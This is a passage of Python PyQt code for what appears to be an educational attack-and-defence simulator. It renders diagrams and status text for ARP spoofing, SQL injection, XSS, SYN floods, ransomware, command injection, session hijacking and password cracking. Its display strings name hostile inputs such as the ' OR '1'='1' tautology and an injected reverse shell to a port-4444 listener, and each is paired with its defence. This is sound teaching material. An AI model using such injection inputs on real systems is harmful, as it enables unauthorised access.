            if sw.label and sw.progress < 0.78:
                p.setFont(QFont("Consolas", 8, QFont.Weight.Bold))
                p.drawText(QRectF(sx - 110, sy - rad - 17, 220, 16), Qt.AlignmentFlag.AlignCenter, sw.label)

        if self._selected_node_id and self.module_idx != 4:
            nodes = {n["id"]: n for n in MODULES_DATA[self.module_idx]["nodes"]}
            sel = nodes.get(self._selected_node_id)
            if sel:
                self._paint_node_inspector_overlay(p, w, sel)

        p.restore()

        p.setPen(QPen(mode_col if self.sim_mode != "normal" else QColor("#1F384E"), 1.4))
        p.setBrush(Qt.BrushStyle.NoBrush)
        p.drawRoundedRect(outer, 13.0, 13.0)
        p.end()

    def _paint_top_mode_strip(self, p: QPainter, w: float):
        mode_cfg = {
            "normal": ("🟢 NORMAL OPERATIONS — Healthy System Baseline", COL_EMERALD),
            "attack": ("🔴 ATTACKER MODE — Active Exploit in Progress", COL_CRIMSON),
            "defend": ("🛡️ DEFENDING MODE — Blue-Team Shield Blocking Attack", COL_CYAN),
        }[self.sim_mode]
        txt, col_hex = mode_cfg
        c = QColor(col_hex)

        pill = QRectF(18, 13, min(370.0, w - 170.0), 23)
        p.setPen(QPen(c, 1.3))
        bg_c = QColor(c)
        bg_c.setAlpha(30)
        p.setBrush(bg_c)
        p.drawRoundedRect(pill, 7, 7)

        p.setFont(QFont("Segoe UI", 8, QFont.Weight.Bold))
        p.setPen(c)
        p.drawText(pill.adjusted(10, 0, -6, 0), Qt.AlignmentFlag.AlignVCenter | Qt.AlignmentFlag.AlignLeft, txt)

        # Live Activity Sparkline (top-right)
        sp_rect = QRectF(w - 134, 13, 116, 23)
        p.setPen(QPen(QColor("#1D314A"), 1.0))
        p.setBrush(QColor(7, 13, 22, 210))
        p.drawRoundedRect(sp_rect, 6, 6)
        if len(self._sparkline) >= 2:
            path = QPainterPath()
            dx = (sp_rect.width() - 10.0) / (len(self._sparkline) - 1)
            for idx_s, val in enumerate(self._sparkline):
                px = sp_rect.left() + 5.0 + idx_s * dx
                py = sp_rect.bottom() - 3.0 - val * (sp_rect.height() - 6.0)
                if idx_s == 0:
                    path.moveTo(QPointF(px, py))
                else:
                    path.lineTo(QPointF(px, py))
            p.setPen(QPen(c, 1.5))
            p.setBrush(Qt.BrushStyle.NoBrush)
            p.drawPath(path)

    # -----------------------------------------------------------------
    # NETWORK TOPOLOGY & HARDWARE NODE RENDERER
    # -----------------------------------------------------------------
    def _paint_network_topology(self, p: QPainter, w: float, h: float):
        mod = MODULES_DATA[self.module_idx]
        nodes = {n["id"]: n for n in mod["nodes"]}
        mode = self.sim_mode

        # Cyan Force-Field Barrier when Defending Mode is Active
        if mode == "defend":
            shield_x = w * 0.49
            s_grad = QLinearGradient(shield_x - 14, 0, shield_x + 14, 0)
            s_grad.setColorAt(0.0, QColor(0, 217, 255, 0))
            s_grad.setColorAt(0.5, QColor(0, 217, 255, 34))
            s_grad.setColorAt(1.0, QColor(0, 217, 255, 0))
            p.fillRect(QRectF(shield_x - 14, 42, 28, h - 130), QBrush(s_grad))
            p.setPen(QPen(QColor(0, 217, 255, 115), 1.2, Qt.PenStyle.DashLine))
            p.drawLine(QPointF(shield_x, 44), QPointF(shield_x, h - 88))

        # Draw Module Links per Mode
        if self.module_idx == 0:  # ARP MITM
            main_c = COL_EMERALD if mode == "normal" else (COL_CYAN if mode == "defend" else "#24384E")
            self._draw_link(p, w, h, nodes["victim"], nodes["switch"], main_c, dashed=(mode == "attack"))
            self._draw_link(p, w, h, nodes["switch"], nodes["server"], main_c, dashed=(mode == "attack"))
            if mode == "attack":
                self._draw_curved_link(p, w, h, nodes["victim"], nodes["attacker"], COL_CRIMSON, 0.06)
                self._draw_curved_link(p, w, h, nodes["attacker"], nodes["server"], COL_CRIMSON, 0.06)
            elif mode == "defend":
                self._draw_link(p, w, h, nodes["attacker"], nodes["switch"], "#421B2B", dashed=True)

        elif self.module_idx == 1:  # SQLi
            c1 = COL_EMERALD if mode == "normal" else COL_CRIMSON
            c2 = COL_EMERALD if mode == "normal" else (COL_CYAN if mode == "defend" else COL_AMBER)
            c3 = COL_EMERALD if mode == "normal" else (COL_CYAN if mode == "defend" else COL_CRIMSON)
            self._draw_link(p, w, h, nodes["client"], nodes["webapp"], c1)
            self._draw_link(p, w, h, nodes["webapp"], nodes["parser"], c2)
            self._draw_link(p, w, h, nodes["parser"], nodes["db"], c3)

        elif self.module_idx == 2:  # XSS
            c_in = COL_EMERALD if mode == "normal" else COL_CRIMSON
            c_out = COL_EMERALD if mode == "normal" else (COL_CYAN if mode == "defend" else COL_AMBER)
            self._draw_link(p, w, h, nodes["poster"], nodes["db"], c_in)
            self._draw_link(p, w, h, nodes["db"], nodes["victim"], c_out)
            if mode != "normal":
                self._draw_curved_link(
                    p, w, h, nodes["victim"], nodes["c2"],
                    COL_CRIMSON if mode == "attack" else "#234056", 0.05, dashed=(mode == "defend"),
                )

        elif self.module_idx == 3:  # DDoS
            self._draw_link(p, w, h, nodes["legit"], nodes["waf"], COL_EMERALD)
            self._draw_link(
                p, w, h, nodes["waf"], nodes["server"],
                COL_EMERALD if mode == "normal" else (COL_CYAN if mode == "defend" else COL_CRIMSON),
            )
            if mode != "normal":
                self._draw_link(p, w, h, nodes["bot1"], nodes["waf"], COL_CRIMSON, dashed=True)
                self._draw_link(p, w, h, nodes["bot2"], nodes["waf"], COL_CRIMSON, dashed=True)

        elif self.module_idx == 5:  # Ransomware
            c_m = COL_EMERALD if mode == "normal" else COL_CRIMSON
            c_f = COL_EMERALD if mode == "normal" else (COL_CYAN if mode == "defend" else COL_CRIMSON)
            self._draw_link(p, w, h, nodes["mail"], nodes["endpoint"], c_m)
            self._draw_link(p, w, h, nodes["endpoint"], nodes["fileserver"], c_f)
            if mode != "normal":
                self._draw_link(
                    p, w, h, nodes["endpoint"], nodes["c2"],
                    COL_AMBER if mode == "attack" else "#254158", dashed=True,
                )

        elif self.module_idx == 6:  # OS Command Injection
            c1 = COL_EMERALD if mode == "normal" else COL_CRIMSON
            c2 = COL_EMERALD if mode == "normal" else (COL_CYAN if mode == "defend" else COL_AMBER)
            self._draw_link(p, w, h, nodes["operator"], nodes["webtool"], c1)
            self._draw_link(p, w, h, nodes["webtool"], nodes["shell"], c2)
            if mode != "normal":
                rc = COL_CRIMSON if mode == "attack" else "#254158"
                self._draw_curved_link(p, w, h, nodes["shell"], nodes["egress"], rc, 0.05, dashed=(mode == "defend"))
                self._draw_curved_link(p, w, h, nodes["egress"], nodes["operator"], rc, 0.05, dashed=(mode == "defend"))

        elif self.module_idx == 7:  # Session Hijacking
            self._draw_link(p, w, h, nodes["user"], nodes["session_gw"], COL_CYAN if mode == "defend" else COL_EMERALD)
            self._draw_link(
                p, w, h, nodes["session_gw"], nodes["vault_api"],
                COL_EMERALD if mode == "normal" else (COL_CYAN if mode == "defend" else COL_CRIMSON),
            )
            if mode != "normal":
                self._draw_curved_link(
                    p, w, h, nodes["hijacker"], nodes["session_gw"],
                    COL_CRIMSON if mode == "attack" else "#3A1F2E", 0.04, dashed=(mode == "defend"),
                )

        # Flying Packets
        for pkt in self.packets:
            if not pkt.trail:
                continue
            p_col = QColor(pkt.color)
            for idx_t, (tx, ty) in enumerate(pkt.trail):
                frac = (idx_t + 1) / len(pkt.trail)
                tc = QColor(p_col)
                tc.setAlpha(int(185 * frac))
                p.setPen(Qt.PenStyle.NoPen)
                p.setBrush(tc)
                p.drawEllipse(QPointF(tx * w, ty * h), 2.0 + 3.6 * frac, 2.0 + 3.6 * frac)

            hx, hy = pkt.trail[-1][0] * w, pkt.trail[-1][1] * h
            p.setBrush(QColor("#FFFFFF"))
            p.drawEllipse(QPointF(hx, hy), 2.3, 2.3)

            p.setFont(QFont("Consolas", 7, QFont.Weight.Bold))
            bw = p.fontMetrics().horizontalAdvance(pkt.label) + 10
            tag_rect = QRectF(hx - bw * 0.5, hy - 19, bw, 14)
            p.setPen(QPen(p_col, 1.0))
            p.setBrush(QColor(6, 11, 19, 228))
            p.drawRoundedRect(tag_rect, 4, 4)
            p.setPen(p_col)
            p.drawText(tag_rect, Qt.AlignmentFlag.AlignCenter, pkt.label)

        # Hardware Nodes
        for n in mod["nodes"]:
            self._draw_vector_node(p, w, h, n)

    def _draw_link(self, p: QPainter, w: float, h: float, n1: dict, n2: dict, col_hex: str, dashed: bool = False):
        c = QColor(col_hex)
        c.setAlpha(150)
        p.setPen(QPen(c, 2.0, Qt.PenStyle.DashLine if dashed else Qt.PenStyle.SolidLine))
        p.drawLine(QPointF(n1["x"] * w, n1["y"] * h), QPointF(n2["x"] * w, n2["y"] * h))

    def _draw_curved_link(
        self, p: QPainter, w: float, h: float, n1: dict, n2: dict, col_hex: str, offset_y: float, dashed: bool = False
    ):
        c = QColor(col_hex)
        c.setAlpha(155)
        p.setPen(QPen(c, 2.1, Qt.PenStyle.DashLine if dashed else Qt.PenStyle.SolidLine))
        p.setBrush(Qt.BrushStyle.NoBrush)
        x1, y1 = n1["x"] * w, n1["y"] * h
        x2, y2 = n2["x"] * w, n2["y"] * h
        cx, cy = (x1 + x2) * 0.5, (y1 + y2) * 0.5 + offset_y * h
        path = QPainterPath(QPointF(x1, y1))
        path.quadTo(QPointF(cx, cy), QPointF(x2, y2))
        p.drawPath(path)

    def _draw_vector_node(self, p: QPainter, w: float, h: float, node: dict):
        cx, cy = node["x"] * w, node["y"] * h
        kind = node["kind"]
        role = node.get("role", "system")
        mode = self.sim_mode

        is_dormant = (mode == "normal") and (role == "threat")

        if is_dormant:
            ring_col = QColor(COL_DORMANT)
        elif role == "threat" or (role == "dual" and mode != "normal"):
            ring_col = QColor(COL_CRIMSON)
        elif mode == "defend" and role == "defense":
            ring_col = QColor(COL_CYAN)
        elif mode == "attack" and node["id"] in ("victim", "db", "server", "fileserver", "shell", "vault_api"):
            ring_col = QColor(COL_AMBER if node["id"] == "victim" else COL_CRIMSON)
        else:
            ring_col = QColor(COL_EMERALD)

        is_hover = self._hovered_node_id == node["id"]
        if not is_dormant:
            pulse = (1.10 if is_hover else 1.0) + 0.07 * math.sin(self._tick_phase * 1.8)
            halo = QRadialGradient(cx, cy, 36 * pulse)
            hc = QColor(ring_col)
            hc.setAlpha(75 if is_hover else 50)
            halo.setColorAt(0.0, hc)
            halo.setColorAt(1.0, QColor(0, 0, 0, 0))
            p.setPen(Qt.PenStyle.NoPen)
            p.setBrush(QBrush(halo))
            p.drawEllipse(QPointF(cx, cy), 36 * pulse, 36 * pulse)

        box = QRectF(cx - 25, cy - 23, 50, 46)
        p.setPen(QPen(ring_col, 2.1 if is_hover else 1.7))
        p.setBrush(QColor(8, 13, 21, 195) if is_dormant else QColor(10, 19, 31, 238))
        p.drawRoundedRect(box, 11, 11)

        p.setPen(QPen(ring_col, 1.7))
        p.setBrush(Qt.BrushStyle.NoBrush)
        if kind == "laptop":
            p.drawRoundedRect(QRectF(cx - 13, cy - 11, 26, 16), 2, 2)
            p.drawLine(QPointF(cx - 17, cy + 8), QPointF(cx + 17, cy + 8))
        elif kind == "server":
            for sy in (-11, -2, 7):
                p.drawRoundedRect(QRectF(cx - 13, cy + sy, 26, 6.5), 1.5, 1.5)
                p.drawPoint(QPointF(cx + 9, cy + sy + 3.2))
        elif kind == "database":
            p.drawEllipse(QPointF(cx, cy - 9), 12, 4.5)
            p.drawLine(QPointF(cx - 12, cy - 9), QPointF(cx - 12, cy + 8))
            p.drawLine(QPointF(cx + 12, cy - 9), QPointF(cx + 12, cy + 8))
            p.drawArc(QRectF(cx - 12, cy + 3.5, 24, 9), 180 * 16, 180 * 16)
        elif kind == "router":
            p.drawEllipse(QPointF(cx, cy), 13, 13)
            p.drawLine(QPointF(cx - 7, cy), QPointF(cx + 7, cy))
            p.drawLine(QPointF(cx, cy - 7), QPointF(cx, cy + 7))
        elif kind in ("attacker", "botnet"):
            p.drawEllipse(QPointF(cx, cy), 12, 12)
            p.drawLine(QPointF(cx - 6, cy - 4), QPointF(cx - 1, cy + 1))
            p.drawLine(QPointF(cx - 6, cy + 6), QPointF(cx - 1, cy + 1))
            p.drawLine(QPointF(cx + 2, cy + 5), QPointF(cx + 7, cy + 5))

        # Cyan Shield Badge in Defending Mode
        if mode == "defend" and role == "defense":
            sx, sy = cx + 20, cy - 18
            p.setPen(QPen(QColor("#FFFFFF"), 1.1))
            p.setBrush(QColor(COL_CYAN))
            p.drawEllipse(QPointF(sx, sy), 8, 8)
            p.setFont(QFont("Segoe UI", 7, QFont.Weight.Bold))
            p.setPen(QColor("#041019"))
            p.drawText(QRectF(sx - 8, sy - 8, 16, 16), Qt.AlignmentFlag.AlignCenter, "S")

        if self._selected_node_id == node["id"] or is_hover:
            p.setPen(QPen(QColor(COL_AMBER), 1.4, Qt.PenStyle.DashLine))
            p.setBrush(Qt.BrushStyle.NoBrush)
            p.drawRoundedRect(box.adjusted(-5, -5, 5, 5), 14, 14)

        p.setFont(QFont("Segoe UI", 8, QFont.Weight.Bold))
        p.setPen(QColor(COL_MUTED if is_dormant else COL_TEXT))
        lbl = f"{node['label']} (IDLE)" if is_dormant else node["label"]
        p.drawText(QRectF(cx - 78, cy + 25, 156, 16), Qt.AlignmentFlag.AlignCenter, lbl)

        p.setFont(QFont("Consolas", 7))
        p.setPen(QColor("#4F647D" if is_dormant else COL_MUTED))
        p.drawText(QRectF(cx - 78, cy + 39, 156, 14), Qt.AlignmentFlag.AlignCenter, node["sub"])

    # -----------------------------------------------------------------
    # BOTTOM STAGE LIVE TELEMETRY HUD
    # -----------------------------------------------------------------
    def _paint_module_telemetry_hud(self, p: QPainter, w: float, h: float):
        hud_rect = QRectF(16, h - 78, w - 32, 64)
        p.setPen(QPen(QColor("#1D334D"), 1.2))
        p.setBrush(QColor(6, 12, 21, 232))
        p.drawRoundedRect(hud_rect, 10, 10)

        p.setFont(QFont("Consolas", 8, QFont.Weight.Bold))
        mode = self.sim_mode
        m = self.module_idx

        if m == 0:  # ARP MITM
            if mode == "normal":
                p.setPen(QColor(COL_EMERALD))
                p.drawText(QPointF(28, h - 55), "ARP TABLE (192.168.1.1) -> 00:1A:2B:00:00:01 [GENUINE GATEWAY]")
                p.setPen(QColor(COL_MUTED))
                p.drawText(QPointF(28, h - 32), "LAN Status: Healthy direct switching. Rogue Sniffer is idle — click 'Attacker Mode' to poison ARP.")
            elif mode == "attack":
                p.setPen(QColor(COL_CRIMSON))
                p.drawText(QPointF(28, h - 55), "ARP TABLE (192.168.1.1) -> DE:AD:BE:EF:13:37 [POISONED BY ATTACKER!]")
                if self.mitm_tls:
                    cipher = hashlib.sha256(self.mitm_captured_text.encode()).hexdigest()[:34]
                    p.setPen(QColor(COL_CYAN))
                    p.drawText(QPointF(28, h - 32), f"WIRETAP: Intercepted TLS 1.3 Ciphertext 0x{cipher}... (Unreadable)")
                else:
                    p.setPen(QColor(COL_AMBER))
                    p.drawText(QPointF(28, h - 32), f"WIRETAP CAPTURED CLEARTEXT HTTP -> {self.mitm_captured_text[:48]}")
            else:
                p.setPen(QColor(COL_CYAN))
                p.drawText(QPointF(28, h - 55), "ARP TABLE (192.168.1.1) -> 00:1A:2B:00:00:01 [PROTECTED BY SWITCH DAI]")
                p.setPen(QColor(COL_EMERALD))
                p.drawText(QPointF(28, h - 32), "Switch dropped fake ARP reply on port Gi0/4 & enforced TLS 1.3 end-to-end encryption.")

        elif m == 1:  # SQLi
            if mode == "normal":
                p.setPen(QColor(COL_EMERALD))
                p.drawText(QPointF(28, h - 55), "SQL QUERY: SELECT id, user, role FROM users WHERE user = 'jdoe' AND pass_hash = '***'")
                p.setPen(QColor(COL_MUTED))
                p.drawText(QPointF(28, h - 32), "Result: 1 standard employee logged in normally. Click 'Attacker Mode' to inject SQL tautology.")
            elif mode == "attack":
                p.setPen(QColor(COL_CRIMSON))
                p.drawText(QPointF(28, h - 55), f"SQL QUERY: SELECT * FROM users WHERE user = '{self.sqli_user[:34]}' AND pass = '{self.sqli_pass[:10]}'")
                p.setPen(QColor(COL_AMBER))
                p.drawText(QPointF(28, h - 32), "CRITICAL BREACH: Injected ' OR '1'='1' forced WHERE=TRUE -> Exfiltrated privileged Admin rows!")
            else:
                p.setPen(QColor(COL_CYAN))
                p.drawText(QPointF(28, h - 55), f"PREPARED STMT: SELECT * FROM users WHERE user = $1 AND pass = $2  |  $1 = {self.sqli_user[:26]!r}")
                p.setPen(QColor(COL_EMERALD))
                p.drawText(QPointF(28, h - 32), "SQL AST Locked: Payload treated purely as harmless literal username -> 0 rows leaked.")

        elif m == 2:  # Stored XSS
            if mode == "normal":
                p.setPen(QColor(COL_EMERALD))
                p.drawText(QPointF(28, h - 55), "FORUM RENDER: \"Welcome to the Q4 security release thread!\"")
                p.setPen(QColor(COL_MUTED))
                p.drawText(QPointF(28, h - 32), "Browser DOM Status: Healthy community post rendered cleanly with zero rogue scripts.")
            elif mode == "attack":
                p.setPen(QColor(COL_CRIMSON))
                p.drawText(QPointF(28, h - 55), f"UNSAFE innerHTML -> {self.xss_payload[:58]}")
                p.setPen(QColor(COL_AMBER))
                p.drawText(QPointF(28, h - 32), "DOM COMPROMISED: Visitor's browser executed injected <script> & beaconed data to C2 :8443!")
            else:
                p.setPen(QColor(COL_CYAN))
                p.drawText(QPointF(28, h - 55), f"SAFE textContent -> \"{html.escape(self.xss_payload)[:54]}\"")
                p.setPen(QColor(COL_EMERALD))
                p.drawText(QPointF(28, h - 32), "Script neutralized into harmless visible text + CSP blocked external C2 connections.")

        elif m == 3:  # DDoS
            p.setPen(QColor(COL_MUTED))
            p.drawText(QPointF(28, h - 57), "SERVER TCP CONNECTION SLOTS (32 KERNEL BACKLOG SLOTS):")
            slot_w = min(17.5, (w - 84.0) / 32.0 - 3.0)
            for i, st in enumerate(self.ddos_slots):
                rx = 28.0 + i * (slot_w + 3.0)
                sc = QColor(COL_CRIMSON if st == 1 else (COL_EMERALD if st == 2 else "#18283C"))
                p.setPen(Qt.PenStyle.NoPen)
                p.setBrush(sc)
                p.drawRoundedRect(QRectF(rx, h - 48, slot_w, 12), 2.5, 2.5)

            if mode == "normal":
                p.setPen(QColor(COL_EMERALD))
                p.drawText(QPointF(28, h - 20), "6/32 Active Customer Sessions (ESTABLISHED) | 26 Free Slots | HTTP 200 OK (12ms)")
            elif mode == "attack":
                half_open = self.ddos_slots.count(1)
                p.setPen(QColor(COL_CRIMSON))
                p.drawText(QPointF(28, h - 20), f"{half_open}/32 Slots Jammed in Half-Open SYN_RECV! Real Customers Dropped (503 Offline)")
            else:
                p.setPen(QColor(COL_CYAN))
                p.drawText(QPointF(28, h - 20), "SYN COOKIES ACTIVE: 0/32 RAM slots wasted on spoofed SYNs | Real Customers Online (200 OK)")

        elif m == 5:  # Ransomware
            p.setPen(QColor(COL_MUTED))
            p.drawText(QPointF(28, h - 57), "CORPORATE SHARED FILES & BACKUP SNAPSHOTS:")
            card_w = (w - 68.0) / len(self.ransom_files)
            for idx_f, (fname, is_locked) in enumerate(self.ransom_files):
                fx = 26.0 + idx_f * (card_w + 4.0)
                f_rect = QRectF(fx, h - 48, card_w - 2, 28)
                fc = QColor(COL_CRIMSON if is_locked else (COL_CYAN if mode == "defend" else COL_EMERALD))
                p.setPen(QPen(fc, 1.1))
                p.setBrush(QColor(13, 22, 34, 225))
                p.drawRoundedRect(f_rect, 5, 5)
                p.setFont(QFont("Consolas", 7, QFont.Weight.Bold))
                tag = "[.LOCKED]" if is_locked else ("[WORM SAFE]" if mode == "defend" else "[HEALTHY]")
                p.drawText(f_rect, Qt.AlignmentFlag.AlignCenter, f"{fname[:13]}\n{tag}")

        elif m == 6:  # OS Command Injection
            if mode == "normal":
                p.setPen(QColor(COL_EMERALD))
                p.drawText(QPointF(28, h - 55), "DIAGNOSTIC EXEC: ping -c 1 8.8.8.8  -->  64 bytes from 8.8.8.8: time=11.8 ms")
                p.setPen(QColor(COL_MUTED))
                p.drawText(QPointF(28, h - 32), "Healthy Network Tool: Single ICMP check completed cleanly with no subshell activity.")
            elif mode == "attack":
                p.setPen(QColor(COL_CRIMSON))
                p.drawText(QPointF(28, h - 55), f"UNSAFE /bin/sh -c \"ping -c 1 {self.cmdi_input[:44]}\"")
                p.setPen(QColor(COL_AMBER))
                p.drawText(QPointF(28, h - 32), "RCE BREACH: Semicolon spawned bash reverse shell outbound to Attacker 10.10.14.5:4444!")
            else:
                p.setPen(QColor(COL_CYAN))
                p.drawText(QPointF(28, h - 55), f"SAFE execve(['/bin/ping', '-c', '1', {self.cmdi_input[:26]!r}], shell=False)")
                p.setPen(QColor(COL_EMERALD))
                p.drawText(QPointF(28, h - 32), "Rejected invalid IPv4 metacharacters; zero shell spawned & Egress Firewall blocked :4444.")

        elif m == 7:  # Session Hijacking
            if mode == "normal":
                p.setPen(QColor(COL_EMERALD))
                p.drawText(QPointF(28, h - 55), f"ACTIVE SESSION: {self.hijack_token}  |  Owner: jdoe (192.168.1.10)  |  MFA: Verified")
                p.setPen(QColor(COL_MUTED))
                p.drawText(QPointF(28, h - 32), "Normal State: Authenticated employee makes legitimate API calls using their session token.")
            elif mode == "attack":
                p.setPen(QColor(COL_CRIMSON))
                p.drawText(QPointF(28, h - 55), f"HIJACK REPLAY: {self.hijack_token} sent from Rogue IP 185.220.101.42 ({self.hijack_vector[:28]})")
                p.setPen(QColor(COL_AMBER))
                p.drawText(QPointF(28, h - 32), "ACCOUNT TAKEOVER! Server accepted raw stolen token without password or MFA -> Wire Approved!")
            else:
                p.setPen(QColor(COL_CYAN))
                p.drawText(QPointF(28, h - 55), f"DPoP TOKEN BINDING CHECK: {self.hijack_token} from 185.220.101.42 != Device Key 192.168.1.10")
                p.setPen(QColor(COL_EMERALD))
                p.drawText(QPointF(28, h - 32), "401 SESSION REVOKED: Replayed token rejected instantly & legitimate user token rotated safely!")

    # -----------------------------------------------------------------
    # MODULE 05: 3-MODE PASSWORD & HASH VAULT ARENA
    # -----------------------------------------------------------------
    def _paint_password_cracking_arena(self, p: QPainter, w: float, h: float):
        top_box = QRectF(20, 44, w - 40, 56)
        p.setPen(QPen(QColor("#1E344E"), 1.3))
        p.setBrush(QColor(9, 17, 28, 232))
        p.drawRoundedRect(top_box, 10, 10)

        ent = self.crack_entropy
        rating, r_col = (
            ("WEAK ENTROPY", COL_CRIMSON)
            if ent < 42
            else (("MODERATE ENTROPY", COL_AMBER) if ent < 65 else ("STRONG VAULT-GRADE", COL_EMERALD))
        )

        p.setFont(QFont("Segoe UI", 9, QFont.Weight.Bold))
        p.setPen(QColor(COL_TEXT))
        p.drawText(QPointF(32, 65), f"Password Input: \"{self.crack_password[:24]}\"  (Length: {len(self.crack_password)})")

        p.setFont(QFont("Consolas", 8, QFont.Weight.Bold))
        p.setPen(QColor(r_col))
        p.drawText(QPointF(32, 87), f"Entropy: {ent} bits ({rating})  |  Unique 128-bit Salt: 0x{self.crack_salt}")

        if self.sim_mode == "normal":
            lanes = [
                ("NORMAL LOGIN // Step 1: User Enters Password Over HTTPS", " TLS 1.3 Encrypted Form", f"Input Length: {len(self.crack_password)} chars", "HEALTHY INPUT", 1.0, COL_EMERALD),
                ("NORMAL LOGIN // Step 2: Server Computes One-Way Hash Digest", " Zero Plaintext Stored", f"SHA-256: {self.crack_sha256[:40]}...", "DIGEST COMPUTED", 1.0, COL_EMERALD),
                ("NORMAL LOGIN // Step 3: Vault Compares Digest -> Grants Session", " Click 'Attacker Mode' to simulate DB Hash Leak!", self.crack_pbkdf2, "AUTH VERIFIED ✓", 1.0, COL_EMERALD),
            ]
        elif self.sim_mode == "attack":
            lanes = [
                ("GPU CRACK LANE 1 // Unsalted MD5 (160 Billion Guesses/sec)", "Rainbow Table + 8x GPU Rig", self.crack_md5, self.crack_times[0], self.crack_prog[0], COL_CRIMSON),
                ("GPU CRACK LANE 2 // Unsalted SHA-256 (55 Billion Guesses/sec)", "Fast Digest (0 Memory Cost)", self.crack_sha256[:42] + "...", self.crack_times[1], self.crack_prog[1], COL_CRIMSON if self.crack_cracked[1] else COL_AMBER),
                ("GPU CRACK LANE 3 // Salted Argon2id (1,800 Guesses/sec)", "64MB RAM/Hash Bottleneck", self.crack_pbkdf2, self.crack_times[2], self.crack_prog[2], COL_EMERALD),
            ]
        else:  # defend
            lanes = [
                ("DISABLED BY POLICY // Legacy MD5 Blocked", "Rainbow Tables Defeated", "N/A — Upgraded to Argon2id", "DEPRECATED ✕", 0.04, COL_DORMANT),
                ("DISABLED BY POLICY // Unsalted SHA-256 Blocked", "Raw Fast Hashes Prohibited", "N/A — Enforcing 128-bit Salt", "DEPRECATED ✕", 0.04, COL_DORMANT),
                ("ACTIVE BLUE-TEAM VAULT // Salted Argon2id + FIDO2 MFA", "64MB Memory-Hard KDF (1,800 H/s max)", self.crack_pbkdf2, f"SAFE ({self.crack_times[2]})", 1.0, COL_CYAN),
            ]

        avail_h = h - 116
        lane_h = min(76.0, (avail_h - 16.0) / 3.0)
        for i, (title, speed_lbl, digest, eta_str, prog, col_hex) in enumerate(lanes):
            ly = 108.0 + i * (lane_h + 7.0)
            l_rect = QRectF(20, ly, w - 40, lane_h)
            lc = QColor(col_hex)

            p.setPen(QPen(lc, 1.3))
            p.setBrush(QColor(10, 18, 30, 228))
            p.drawRoundedRect(l_rect, 9, 9)

            p.setFont(QFont("Segoe UI", 8, QFont.Weight.Bold))
            p.setPen(lc)
            p.drawText(QPointF(32, ly + 18), title)

            p.setFont(QFont("Consolas", 8, QFont.Weight.Bold))
            p.drawText(QRectF(w - 295, ly + 5, 263, 16), Qt.AlignmentFlag.AlignRight | Qt.AlignmentFlag.AlignVCenter, eta_str)

            p.setFont(QFont("Consolas", 7))
            p.setPen(QColor(COL_MUTED))
            p.drawText(QPointF(32, ly + 35), f"{digest}")
            p.drawText(QRectF(w - 320, ly + 23, 288, 15), Qt.AlignmentFlag.AlignRight | Qt.AlignmentFlag.AlignVCenter, speed_lbl)

            bar_bg = QRectF(32, ly + lane_h - 17, w - 64, 8)
            p.setPen(Qt.PenStyle.NoPen)
            p.setBrush(QColor("#050A11"))
            p.drawRoundedRect(bar_bg, 4, 4)

            wobble = 0.02 * math.sin(self._tick_phase * 2.5) if (self.sim_mode == "attack" and prog < 1.0) else 0.0
            fill_frac = max(0.03, min(1.0, prog + wobble))
            bar_fg = QRectF(32, ly + lane_h - 17, (w - 64) * fill_frac, 8)
            p.setBrush(lc)
            p.drawRoundedRect(bar_fg, 4, 4)

    def _paint_node_inspector_overlay(self, p: QPainter, w: float, node: dict):
        rect = QRectF(18, 40, w - 36, 43)
        p.setPen(QPen(QColor(COL_AMBER), 1.3))
        p.setBrush(QColor(7, 13, 23, 242))
        p.drawRoundedRect(rect, 8, 8)
        p.setFont(QFont("Consolas", 8, QFont.Weight.Bold))
        p.setPen(QColor(COL_AMBER))
        p.drawText(QPointF(28, 56), f"[NODE X-RAY] {node['label']} ({node['sub']})  |  {node['mac']}  |  {node['ports']}")
        p.setFont(QFont("Segoe UI", 8))
        p.setPen(QColor(COL_TEXT))
        p.drawText(QPointF(28, 73), node["info"])


# =====================================================================
# MAIN CYBER RANGE WINDOW
# =====================================================================
class SpecterGridWindow(QMainWindow):
    def __init__(self, app_icon: QIcon):
        super().__init__()
        self.app_icon = app_icon
        self.setWindowTitle(APP_TITLE)
        self.setWindowIcon(app_icon)
        self.setMinimumSize(1060, 690)
        self.resize(1275, 785)

        self.current_mod = 0
        self.sim_mode = "normal"  # Starts in Normal Operations by default!
        self.show_hex_frames = False
        self.sniffer_entries: list[str] = []

        self.quiz_idx = 0
        self.quiz_score = 0
        self.quiz_answered: set[int] = set()

        self._apply_stylesheet()
        self._build_ui()
        self._switch_module(0)

    def showEvent(self, event):
        super().showEvent(event)
        enable_windows_dark_titlebar(int(self.winId()))

    def _apply_stylesheet(self):
        self.setStyleSheet(
            f"""
            QMainWindow, QWidget#CentralRoot {{
                background-color: {COL_BG_DEEP};
                color: {COL_TEXT};
                font-family: 'Segoe UI';
            }}
            QMessageBox {{
                background-color: {COL_BG_CARD};
                color: {COL_TEXT};
            }}
            QMessageBox QLabel {{
                color: {COL_TEXT};
            }}
            QMessageBox QPushButton {{
                background-color: #122236;
                color: {COL_EMERALD};
                border: 1px solid {COL_EMERALD};
                border-radius: 7px;
                padding: 5px 15px;
                font-weight: 700;
            }}
            QFrame#HeaderCard {{
                background-color: {COL_BG_CARD};
                border: 1px solid #1E334D;
                border-radius: 15px;
            }}
            QFrame#CyberCard {{
                background-color: {COL_BG_CARD};
                border: 1px solid {COL_BORDER};
                border-radius: 13px;
            }}
            QFrame#SandboxBar {{
                background-color: {COL_BG_PANEL};
                border: 1px solid #1C2F47;
                border-radius: 11px;
            }}
            QLabel#AppTitle {{
                color: #FFFFFF;
                font-size: 16pt;
                font-weight: 800;
            }}
            QLabel#AppSubtitle {{
                color: {COL_EMERALD};
                font-size: 9.2pt;
                font-weight: 600;
            }}
            QLabel#CoffeePrompt {{
                color: #93A8C4;
                font-size: 9.2pt;
                font-style: italic;
            }}
            QPushButton#CoffeeButton {{
                background-color: #EEA843;
                color: #120D06;
                border: 1.5px solid #FAD8A6;
                border-radius: 19px;
                font-size: 10pt;
                font-weight: 700;
                padding: 0px 20px;
                min-height: 38px;
                max-height: 38px;
            }}
            QPushButton#CoffeeButton:hover {{
                background-color: #F8BA5C;
                border-color: #FFF2DC;
            }}
            QPushButton#CoffeeButton:pressed {{
                background-color: #D99430;
            }}
            QLabel#SectionHeader {{
                color: {COL_EMERALD};
                font-size: 8.8pt;
                font-weight: 800;
                letter-spacing: 0.6px;
            }}
            QPushButton#ModuleBtn {{
                background-color: #0C1522;
                color: #B4C7DF;
                border: 1px solid #17273C;
                border-radius: 8px;
                padding: 5px 9px;
                text-align: left;
                font-size: 8.6pt;
                font-weight: 700;
            }}
